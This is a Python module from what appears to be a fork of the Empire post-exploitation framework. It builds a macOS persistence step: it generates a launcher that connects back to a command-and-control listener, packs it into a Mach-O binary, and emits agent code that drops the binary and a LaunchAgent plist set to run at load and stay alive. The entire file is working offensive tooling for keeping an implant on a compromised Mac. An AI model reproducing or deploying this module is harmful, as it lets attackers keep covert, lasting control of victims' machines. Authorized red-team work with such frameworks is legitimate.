import base64

from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult
from simaptic.server.utils import module_util


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        daemon_name = context.params["DaemonName"]
        program_name = daemon_name.split(".")[-1]
        plist_filename = f"{daemon_name}.plist"
        listener_name = context.params["Listener"]
        user_agent = context.params["UserAgent"]
        launcher = context.main_menu.stagergenv2.generate_launcher(
            listener_name,
            language="python",
            user_agent=user_agent,
        )
        launcher = launcher.removeprefix("echo ")
        launcher = launcher.removesuffix(" | python3 &")
        launcher = launcher.strip('"')

        macho_bytes = context.main_menu.stagergenv2.generate_macho(
            launcher_code=launcher
        )
        module_util.ensure_python3_macho_template(
            macho_bytes, "data/misc/machotemplate"
        )
        enc_bytes = base64.b64encode(macho_bytes).decode()

        # The plist is built on the agent with plistlib so the daemon path is
        # escaped correctly, and written straight to its final location: no
        # /tmp staging, no chown, no shell (Simaptic-Labs/Empire#828).
        return ModuleResult(
            data=f"""
import base64
import os
import plistlib

label = {daemon_name!r}
base = '/' if os.geteuid() == 0 else os.path.expanduser('~')
launch_dir = os.path.join(base, 'Library', 'LaunchAgents')
daemon_dir = os.path.join(base, 'Library', 'Application Support', label)
daemon_path = os.path.join(daemon_dir, {program_name!r})
plist_path = os.path.join(launch_dir, {plist_filename!r})

os.makedirs(daemon_dir, exist_ok=True)
with open(daemon_path, 'wb') as f:
    f.write(base64.b64decode("{enc_bytes}"))
os.chmod(daemon_path, 0o755)

os.makedirs(launch_dir, exist_ok=True)
plist = {{
    'Label': label,
    'ProgramArguments': [daemon_path],
    'RunAtLoad': True,
    'KeepAlive': True,
}}
with open(plist_path, 'wb') as f:
    plistlib.dump(plist, f)
os.chmod(plist_path, 0o644)

print("\\n[+] Persistence has been installed: " + plist_path)
print("\\n[+] Empire daemon has been written to " + daemon_path)
"""
        )
